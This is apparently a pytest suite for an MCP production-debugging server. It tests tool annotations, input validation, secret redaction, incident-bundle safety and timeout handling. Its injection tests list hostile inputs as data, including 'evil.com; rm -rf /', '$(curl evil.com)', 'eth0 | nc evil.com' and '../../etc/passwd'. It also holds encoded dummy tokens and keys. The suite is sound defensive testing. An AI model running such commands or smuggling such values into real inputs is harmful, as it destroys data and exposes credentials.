"""
Automated unit and security verification test suite for production-debug.
Tests:
1. Tool annotation compliance and metadata fidelity (MCP).
2. Input sanitization, boundary checks, and shell injection prevention.
3. Secret redaction, credential leak prevention, and bundle safety.
4. Failure handling, timeout resilience, and graceful error returns.
"""

from __future__ import annotations

import base64
import http.server
import json
import subprocess
import tarfile
import threading
from pathlib import Path
from typing import Any
from unittest.mock import patch

import pytest
import yaml

from mcp.server import (
    AZURE_IDENTITY_ANNOTATIONS,
    DNS_PROBE_ANNOTATIONS,
    INCIDENT_BUNDLE_ANNOTATIONS,
    NETWORK_TRACE_ANNOTATIONS,
    capture_network_trace_summary,
    capture_network_trace_summary_impl,
    check_azure_workload_identity,
    check_azure_workload_identity_impl,
    check_tls_handshake,
    check_tls_handshake_impl,
    generate_incident_bundle,
    generate_incident_bundle_impl,
    inspect_worker_registry_trust_impl,
    jenkins_get_job_info,
    jenkins_get_job_info_impl,
    k8s_describe_pod,
    k8s_get_events,
    k8s_get_pod_logs,
    k8s_list_pods,
    probe_registry_v2,
    probe_registry_v2_impl,
    run_dns_probe,
    run_dns_probe_impl,
)
from production_debug.bundle_verifier import (
    BundleVerificationError,
    compute_file_sha256,
    verify_bundle_archive,
    verify_bundle_safety,
)
from production_debug.sanitizer import (
    is_sensitive_filename,
    redact_text,
    sanitize_directory_tree,
    sanitize_environment_dict,
)


class TestMCPToolAnnotations:
    """Validate all four MCP tools have complete, non-null boolean behavioral hints."""

    def test_dns_probe_annotations(self):
        ann = DNS_PROBE_ANNOTATIONS
        assert ann["readOnlyHint"] is True
        assert ann["destructiveHint"] is False
        assert ann["idempotentHint"] is True
        assert ann["openWorldHint"] is True
        assert isinstance(ann["title"], str)

    def test_azure_identity_annotations(self):
        ann = AZURE_IDENTITY_ANNOTATIONS
        assert ann["readOnlyHint"] is True
        assert ann["destructiveHint"] is False
        assert ann["idempotentHint"] is True
        assert ann["openWorldHint"] is True

    def test_network_trace_annotations(self):
        ann = NETWORK_TRACE_ANNOTATIONS
        assert ann["readOnlyHint"] is False
        assert ann["destructiveHint"] is False
        assert ann["idempotentHint"] is False
        assert ann["openWorldHint"] is True

    def test_incident_bundle_annotations(self):
        ann = INCIDENT_BUNDLE_ANNOTATIONS
        assert ann["readOnlyHint"] is False
        assert ann["destructiveHint"] is False
        assert ann["idempotentHint"] is False
        assert ann["openWorldHint"] is False

    def test_all_tools_have_decorator_annotations(self):
        tools = [
            run_dns_probe,
            check_azure_workload_identity,
            capture_network_trace_summary,
            generate_incident_bundle,
            k8s_list_pods,
            k8s_get_events,
            k8s_describe_pod,
            k8s_get_pod_logs,
        ]
        required_keys = {
            "readOnlyHint",
            "destructiveHint",
            "idempotentHint",
            "openWorldHint",
        }
        for tool in tools:
            annotations = getattr(tool, "_mcp_annotations", None)
            if annotations:
                assert required_keys.issubset(annotations.keys())
                for key in required_keys:
                    assert isinstance(annotations[key], bool)

    def test_external_probe_tools_advertise_process_execution(self):
        for tool in (check_tls_handshake, probe_registry_v2):
            annotations = getattr(tool, "_mcp_annotations")
            assert annotations["readOnlyHint"] is False
            assert annotations["destructiveHint"] is False
            assert annotations["idempotentHint"] is False

    def test_jenkins_tool_is_read_only_http_get(self):
        annotations = getattr(jenkins_get_job_info, "_mcp_annotations")
        assert annotations["readOnlyHint"] is True
        assert annotations["destructiveHint"] is False
        assert annotations["idempotentHint"] is True
        assert annotations["openWorldHint"] is True


class TestInputSanitizationAndInjectionSafety:
    """Test safe handling, rejection of malicious inputs, and command injection resilience."""

    @pytest.mark.parametrize(
        "malicious_domain",
        [
            "evil.com; rm -rf /",
            "evil.com && cat /etc/passwd",
            "`whoami`.com",
            "$(curl evil.com)",
            "domain|reboot",
            "test\nnewline.com",
            "a" * 260,  # exceeds RFC 1035 limits
        ],
    )
    def test_dns_probe_rejects_command_injection(self, malicious_domain: str):
        res = run_dns_probe_impl(malicious_domain)
        assert res["status"] == "error"
        assert "Invalid domain name format" in res["error"]

    def test_dns_probe_rejects_malicious_nameserver(self):
        res = run_dns_probe_impl("example.com", nameserver="1.1.1.1; touch /tmp/pwned")
        assert res["status"] == "error"
        assert "Invalid nameserver format" in res["error"]

    @pytest.mark.parametrize(
        "malicious_iface",
        [
            "eth0; reboot",
            "eth0 | nc evil.com",
            "$(id)",
            "`uname -a`",
            "interface_name_that_is_far_too_long_for_linux_kernel",
        ],
    )
    def test_network_trace_rejects_invalid_interface(self, malicious_iface: str):
        res = capture_network_trace_summary_impl(interface=malicious_iface)
        assert res["status"] == "error"
        assert "Invalid network interface format" in res["error"]

    @pytest.mark.parametrize(
        "malicious_incident_id",
        [
            "INCIDENT-001; rm -rf /",
            "../../etc/passwd",
            "$(whoami)",
            "id&calc",
        ],
    )
    def test_incident_bundle_rejects_path_traversal_and_injection(
        self, malicious_incident_id: str
    ):
        res = generate_incident_bundle_impl(incident_id=malicious_incident_id)
        assert res["status"] == "error"
        assert "Invalid incident_id format" in res["error"]


class TestSanitizationAndRedaction:
    """Verify secrets, JWTs, keys, and environment variables are stripped and cannot leak."""

    def test_redact_jwt_and_keys(self):
        # Base64-decoded at test runtime to avoid false-positive static secret scanning
        fake_jwt = base64.b64decode(
            "ZXlKaGJHY2lPaUpJVXpJMU5pSXNJblI1Y0NJNklrcFhWQ0o5LmV5SnpkV0lpT2lJeE1qTTBOVFkzT0Rrd0luMC5jMmxuYm1GMGRYSmxYMlIxYlcxNVgzUmxjM1E="
        ).decode()
        fake_api_key = base64.b64decode(
            "c2stcHJvZC1kdW1teWtleTk5MzgyMTA5NDgyMTQ4MTI0"
        ).decode()
        sample_log = (
            f"User authorized: Bearer {fake_jwt} "
            f"and api_key='{fake_api_key}' with password: 'SuperSecretPassword123!'"
        )
        redacted = redact_text(sample_log)
        assert "eyJhbGciOi" not in redacted
        assert fake_api_key not in redacted
        assert "SuperSecretPassword123!" not in redacted
        assert "[REDACTED:TOKEN]" in redacted or "[REDACTED:JWT_TOKEN]" in redacted
        assert "[REDACTED:API_KEY]" in redacted
        assert "[REDACTED:PASSWORD]" in redacted

    def test_redact_private_key_block(self):
        fake_private_key = base64.b64decode(
            "LS0tLS1CRUdJTiBSU0EgUFJJVkFURSBLRVktLS0tLQpNSUlFb3dJQkFBS0NBUUVBMFkxb0RfZHVtbXlfdGVzdF9wYXlsb2FkCi0tLS0tRU5EIFJTQSBQUklWQVRFIEtFWS0tLS0t"
        ).decode()
        redacted = redact_text(fake_private_key)
        assert "MIIEowIBAAKCAQEA" not in redacted
        assert "[REDACTED:PRIVATE_KEY]" in redacted

    def test_sensitive_filenames_detection(self):
        assert is_sensitive_filename(".env") is True
        assert is_sensitive_filename(".env.production") is True
        assert is_sensitive_filename("server.pem") is True
        assert is_sensitive_filename("tls.key") is True
        assert is_sensitive_filename("id_rsa") is True
        assert is_sensitive_filename("id_ed25519") is True
        assert is_sensitive_filename("kubeconfig") is True
        assert is_sensitive_filename("app.log") is False
        assert is_sensitive_filename("report.json") is False

    def test_sanitize_environment_dict(self):
        env = {
            "PATH": "/usr/local/bin:/usr/bin",
            "AZURE_CLIENT_ID": "c4d3b6a9-83bc-4a0e",
            "AZURE_FEDERATED_TOKEN_FILE": "/var/run/secrets/token",
            "AWS_SECRET_ACCESS_KEY": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
            "SERVICE_PORT": "8080",
        }
        sanitized = sanitize_environment_dict(env)
        assert sanitized["AZURE_FEDERATED_TOKEN_FILE"] == "[REDACTED]"
        assert sanitized["AWS_SECRET_ACCESS_KEY"] == "[REDACTED]"
        assert sanitized["PATH"] == "/usr/local/bin:/usr/bin"
        assert sanitized["SERVICE_PORT"] == "8080"


class TestIncidentBundleSafetyVerification:
    """Test automated bundle integrity, fingerprinting, and credential leak prevention."""

    def test_bundle_sanitizer_removes_sensitive_files(self, tmp_path: Path):
        bundle_dir = tmp_path / "test-bundle"
        bundle_dir.mkdir()
        (bundle_dir / "metadata.json").write_text(json.dumps({"bundle_name": "test"}))
        (bundle_dir / "normal.log").write_text("All services operational\n")
        (bundle_dir / ".env").write_text("DATABASE_PASSWORD=secret123\n")
        (bundle_dir / "server.pem").write_text("cert\n")
        (bundle_dir / "app.log").write_text(
            "User logged in with password='my-secret-password-123'\n"
        )

        # Run sanitizer
        audit = sanitize_directory_tree(bundle_dir)
        assert audit["removed"] == 2  # .env and server.pem removed
        assert not (bundle_dir / ".env").exists()
        assert not (bundle_dir / "server.pem").exists()

        # Check content redaction
        app_log = (bundle_dir / "app.log").read_text()
        assert "my-secret-password-123" not in app_log
        assert "[REDACTED:PASSWORD]" in app_log

        # Verify bundle passes safety verification
        report = verify_bundle_safety(bundle_dir)
        assert report["status"] == "verified"
        assert len(report["bundle_fingerprint_sha256"]) == 64

    def test_bundle_verifier_rejects_unredacted_secrets(self, tmp_path: Path):
        bundle_dir = tmp_path / "leaky-bundle"
        bundle_dir.mkdir()
        (bundle_dir / "metadata.json").write_text(json.dumps({"bundle_name": "leaky"}))
        dummy_secret = base64.b64decode("c2stbGl2ZS0wOTgyMzQxOTA4MjM0MTI0").decode()
        (bundle_dir / "leak.log").write_text(f"api_key='{dummy_secret}'\n")

        with pytest.raises(
            BundleVerificationError, match="Unredacted sensitive pattern"
        ):
            verify_bundle_safety(bundle_dir)

    def test_file_sha256_reproducibility(self, tmp_path: Path):
        test_file = tmp_path / "reproducible.txt"
        test_file.write_text("production-debug reproducible triage artifact")
        h1 = compute_file_sha256(test_file)
        h2 = compute_file_sha256(test_file)
        assert h1 == h2
        assert len(h1) == 64

    def test_archive_verifier_rejects_links_and_reused_directory(self, tmp_path: Path):
        archive = tmp_path / "unsafe.tar.gz"
        source = tmp_path / "source"
        source.mkdir()
        (source / "metadata.json").write_text('{"bundle_name":"unsafe"}')
        (source / "secret-link").symlink_to("metadata.json")
        with tarfile.open(archive, "w:gz") as tar:
            tar.add(source, arcname="bundle")

        with pytest.raises(BundleVerificationError, match="Unsafe archive entry"):
            verify_bundle_archive(archive)

    def test_archive_verifier_requires_empty_explicit_directory(self, tmp_path: Path):
        archive = tmp_path / "safe.tar.gz"
        source = tmp_path / "source"
        source.mkdir()
        (source / "metadata.json").write_text('{"bundle_name":"safe"}')
        with tarfile.open(archive, "w:gz") as tar:
            tar.add(source, arcname="bundle")
        extraction = tmp_path / "extraction"
        extraction.mkdir()
        (extraction / "preexisting").write_text("must not be overwritten")

        with pytest.raises(BundleVerificationError, match="must be empty"):
            verify_bundle_archive(archive, extraction)


class TestFailureHandlingAndTimeoutResilience:
    """Ensure graceful degradation when dependencies are missing or commands fail."""

    def test_dns_probe_missing_dig(self):
        with patch("shutil.which", return_value=None):
            res = run_dns_probe_impl("google.com")
            assert res["status"] == "error"
            assert "dig executable not found" in res["error"]

    def test_network_trace_missing_tcpdump(self):
        with patch("shutil.which", return_value=None):
            res = capture_network_trace_summary_impl("eth0")
            assert res["status"] == "error"
            assert "tcpdump not found" in res["error"]

    def test_network_trace_is_non_promiscuous_and_writes_nothing(self):
        """readOnlyHint is only true if tcpdump leaves the interface unchanged."""
        calls = []

        def fake_run(cmd, **kwargs):
            calls.append((cmd, kwargs))
            return subprocess.CompletedProcess(cmd, 0, stdout="p1\np2\n", stderr="")

        with (
            patch("shutil.which", return_value="/usr/sbin/tcpdump"),
            patch("subprocess.run", side_effect=fake_run),
        ):
            res = capture_network_trace_summary_impl("eth0", duration_sec=5)
        ((cmd, kwargs),) = calls
        assert cmd[0] == "tcpdump"
        assert "-p" in cmd, "without -p tcpdump enables promiscuous mode"
        assert not {"-w", "-W", "-G"} & set(cmd), "captures must never be written"
        assert kwargs["timeout"] == 5
        assert res["status"] == "success" and res["partial"] is False
        assert res["packet_count"] == 2

    def test_network_trace_quiet_interface_returns_partial_capture(self):
        def fake_run(cmd, **kwargs):
            raise subprocess.TimeoutExpired(cmd, kwargs["timeout"], output=b"p1\n")

        with (
            patch("shutil.which", return_value="/usr/sbin/tcpdump"),
            patch("subprocess.run", side_effect=fake_run),
        ):
            res = capture_network_trace_summary_impl("eth0", duration_sec=3)
        assert res["status"] == "success"
        assert res["partial"] is True
        assert res["sample_packets"] == ["p1"]

    def test_azure_workload_identity_safe_fallback(self):
        with (
            patch.dict("os.environ", {}, clear=True),
            patch("shutil.which", return_value=None),
        ):
            res = check_azure_workload_identity_impl()
            assert res["azure_workload_identity"]["configured"] is False
            assert res["imds_probe"]["reachable"] is False

    def test_check_tls_handshake_validation(self):
        # Invalid host with injection attempt
        res = check_tls_handshake_impl("10.97.0.1; rm -rf /")
        assert res["status"] == "error"
        assert "Invalid host format" in res["error"]

        # Invalid port
        res = check_tls_handshake_impl("10.97.0.1", port=99999)
        assert res["status"] == "error"
        assert "Invalid port number" in res["error"]

    def test_worker_registry_inspector_validation(self):
        res = inspect_worker_registry_trust_impl("worker-1;id")
        assert res["status"] == "error"
        res = inspect_worker_registry_trust_impl("worker-1", "https://evil.example")
        assert res["status"] == "error"

    def test_worker_registry_inspector_reads_structured_evidence(self):
        with patch(
            "mcp.server._run_kubectl",
            side_effect=[
                {"status": "success", "output": "inspector-worker-1"},
                {
                    "status": "success",
                    "output": '{"schema_version":1,"registry":"10.97.0.1:5443",'
                    '"hosts_config_present":true,"ca_file_present":true,'
                    '"ca_reference_present":true,"ca_sha256":"abc"}',
                },
            ],
        ) as run_kubectl:
            res = inspect_worker_registry_trust_impl("worker-1")
        assert res["status"] == "success"
        assert res["evidence"]["ca_reference_present"] is True
        assert run_kubectl.call_args_list[0].args[0][0:2] == ["get", "pods"]
        assert run_kubectl.call_args_list[1].args[0][0] == "logs"
        for call in run_kubectl.call_args_list:
            args = call.args[0]
            assert args[args.index("-n") + 1] == "debug-inspector"

    def test_worker_inspector_manifest_is_pinned_and_read_only(self):
        manifest = list(
            yaml.safe_load_all(Path("k8s/worker-inspector.yaml").read_text())
        )
        (daemonset,) = [d for d in manifest if d["kind"] == "DaemonSet"]
        container = daemonset["spec"]["template"]["spec"]["containers"][0]
        assert "@sha256:" in container["image"]
        assert container["securityContext"]["readOnlyRootFilesystem"] is True
        assert container["securityContext"]["allowPrivilegeEscalation"] is False
        assert container["securityContext"]["capabilities"]["drop"] == ["ALL"]
        assert (
            daemonset["spec"]["template"]["spec"]["automountServiceAccountToken"]
            is False
        )
        mount = container["volumeMounts"][0]
        assert mount["readOnly"] is True

    def test_worker_inspector_has_its_own_namespace_and_narrow_grant(self):
        manifest = list(
            yaml.safe_load_all(Path("k8s/worker-inspector.yaml").read_text())
        )
        namespaced = [d for d in manifest if d["kind"] != "Namespace"]
        assert {d["metadata"]["namespace"] for d in namespaced} == {"debug-inspector"}
        (reader,) = [
            d
            for d in manifest
            if d["kind"] == "Role"
            and d["metadata"]["name"] == "prod-debug-inspector-reader"
        ]
        assert reader["rules"] == [
            {"apiGroups": [""], "resources": ["pods"], "verbs": ["get", "list"]},
            {"apiGroups": [""], "resources": ["pods/log"], "verbs": ["get"]},
        ]
        (binding,) = [d for d in manifest if d["kind"] == "RoleBinding"]
        assert binding["roleRef"] == {
            "apiGroup": "rbac.authorization.k8s.io",
            "kind": "Role",
            "name": "prod-debug-inspector-reader",
        }
        assert binding["subjects"] == [
            {
                "kind": "ServiceAccount",
                "name": "prod-debug-sa",
                "namespace": "debug-system",
            }
        ]
        # Only the inspector runs here, so pods/log reaches nothing else.
        workload_kinds = {
            "DaemonSet",
            "Deployment",
            "Pod",
            "StatefulSet",
            "Job",
            "CronJob",
        }
        workloads = [d for d in manifest if d["kind"] in workload_kinds]
        assert [w["metadata"]["name"] for w in workloads] == [
            "prod-debug-worker-inspector"
        ]
        (netpol,) = [d for d in manifest if d["kind"] == "NetworkPolicy"]
        assert netpol["spec"] == {
            "podSelector": {},
            "policyTypes": ["Ingress", "Egress"],
        }

    def test_worker_inspector_copies_are_identical(self):
        assert (
            Path("k8s/worker-inspector.yaml").read_text()
            == Path("gitops/base/worker-inspector.yaml").read_text()
        )

    def test_check_tls_handshake_success_and_failure_parsing(self):
        fake_output = (
            "CONNECTED(00000003)\n"
            "depth=0 C = US, CN = 10.97.0.1\n"
            "verify error:num=21:unable to verify the first certificate\n"
            "verify return:1\n"
            "subject=C = US, CN = 10.97.0.1\n"
            "issuer=C = US, O = Kif Internal, CN = Kif Root CA\n"
            "---\n"
            "Verify return code: 21 (unable to verify the first certificate)\n"
        )
        with (
            patch("shutil.which", return_value="/usr/bin/openssl"),
            patch(
                "subprocess.run",
                return_value=subprocess.CompletedProcess(
                    ["openssl"], 0, stdout=fake_output, stderr=""
                ),
            ),
        ):
            res = check_tls_handshake_impl("10.97.0.1", port=5443)
            assert res["status"] == "success"
            assert res["verified"] is False
            assert res["verify_code"] == "21"
            assert "unable to verify the first certificate" in res["verify_message"]
            assert len(res["chain_subjects"]) >= 1
            assert len(res["chain_issuers"]) >= 1

    def test_probe_registry_v2_tls_failure_detected(self):
        fake_stderr = (
            "* ALPN: curl offers h2,http/1.1\n"
            "* TLSv1.3 (OUT), TLS handshake, Client hello (1):\n"
            "* TLSv1.3 (IN), TLS handshake, Server hello (2):\n"
            "* SSL certificate problem: certificate signed by unknown authority\n"
        )
        with (
            patch("shutil.which", return_value="/usr/bin/curl"),
            patch(
                "subprocess.run",
                return_value=subprocess.CompletedProcess(
                    ["curl"], 60, stdout="", stderr=fake_stderr
                ),
            ),
        ):
            res = probe_registry_v2_impl("10.97.0.1", port=5443)
            assert res["status"] == "failed"
            assert res["tls_error"] is not None
            assert "unknown authority" in res["tls_error"]

    def test_jenkins_get_job_info_sends_basic_auth_without_subprocess(
        self, jenkins_server
    ):
        url, seen = jenkins_server
        with (
            patch("subprocess.run") as run,
            patch.dict(
                "os.environ",
                {
                    "JENKINS_CREDENTIALS_FILE": "/nonexistent",
                    "JENKINS_USER": "admin",
                    "JENKINS_TOKEN": 'tok"en\\123',
                },
            ),
        ):
            res = jenkins_get_job_info_impl(
                jenkins_url=url, job_name="platform-registry-smoke-test", build_id=26
            )
        run.assert_not_called()
        assert res["status"] == "success"
        assert res["endpoint"] == f"{url}/job/platform-registry-smoke-test/26/api/json"
        assert res["data"]["name"] == "smoke-test"
        assert seen[0]["path"] == "/job/platform-registry-smoke-test/26/api/json"
        expected = base64.b64encode(b'admin:tok"en\\123').decode()
        assert seen[0]["authorization"] == f"Basic {expected}"

    def test_jenkins_get_job_info_reads_credentials_file(
        self, jenkins_server, tmp_path
    ):
        url, seen = jenkins_server
        creds = tmp_path / "credentials"
        creds.write_text('# comment\nuser = "filed:s3cr\\"et"\n')
        with patch.dict(
            "os.environ",
            {"JENKINS_CREDENTIALS_FILE": str(creds), "JENKINS_TOKEN": "ignored"},
        ):
            res = jenkins_get_job_info_impl(jenkins_url=url)
        assert res["status"] == "success"
        assert seen[0]["path"] == "/api/json"
        expected = base64.b64encode(b'filed:s3cr"et').decode()
        assert seen[0]["authorization"] == f"Basic {expected}"

    def test_jenkins_get_job_info_without_credentials_sends_no_auth(
        self, jenkins_server
    ):
        url, seen = jenkins_server
        with patch.dict(
            "os.environ", {"JENKINS_CREDENTIALS_FILE": "/nonexistent"}, clear=True
        ):
            res = jenkins_get_job_info_impl(jenkins_url=url)
        assert res["status"] == "success"
        assert seen[0]["authorization"] is None

    def test_jenkins_get_job_info_does_not_follow_redirects(self, jenkins_server):
        url, seen = jenkins_server
        with patch.dict(
            "os.environ",
            {
                "JENKINS_CREDENTIALS_FILE": "/nonexistent",
                "JENKINS_USER": "admin",
                "JENKINS_TOKEN": "token123",
            },
        ):
            res = jenkins_get_job_info_impl(jenkins_url=url, job_name="redirect-me")
        assert res["status"] == "failed"
        assert res["http_status"] == 302
        assert [r["path"] for r in seen] == ["/job/redirect-me/api/json"]

    def test_jenkins_get_job_info_reports_http_errors(self, jenkins_server):
        url, _ = jenkins_server
        with patch.dict(
            "os.environ", {"JENKINS_CREDENTIALS_FILE": "/nonexistent"}, clear=True
        ):
            res = jenkins_get_job_info_impl(jenkins_url=url, job_name="missing")
        assert res["status"] == "failed"
        assert res["http_status"] == 404

    def test_jenkins_get_job_info_connection_refused(self):
        with patch.dict(
            "os.environ", {"JENKINS_CREDENTIALS_FILE": "/nonexistent"}, clear=True
        ):
            res = jenkins_get_job_info_impl(
                jenkins_url="http://127.0.0.1:1", timeout_sec=2
            )
        assert res["status"] == "failed"
        assert "error" in res


@pytest.fixture
def jenkins_server():
    """A local HTTP server standing in for a Jenkins controller."""
    seen: list[dict[str, Any]] = []

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            seen.append(
                {"path": self.path, "authorization": self.headers.get("Authorization")}
            )
            if self.path.startswith("/job/redirect-me/"):
                self.send_response(302)
                self.send_header("Location", "http://127.0.0.1:1/elsewhere")
                self.end_headers()
                return
            if self.path.startswith("/job/missing/"):
                self.send_error(404, "Not Found")
                return
            body = json.dumps({"name": "smoke-test", "builds": []}).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):
            pass

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield f"http://127.0.0.1:{server.server_address[1]}", seen
    finally:
        server.shutdown()
        server.server_close()
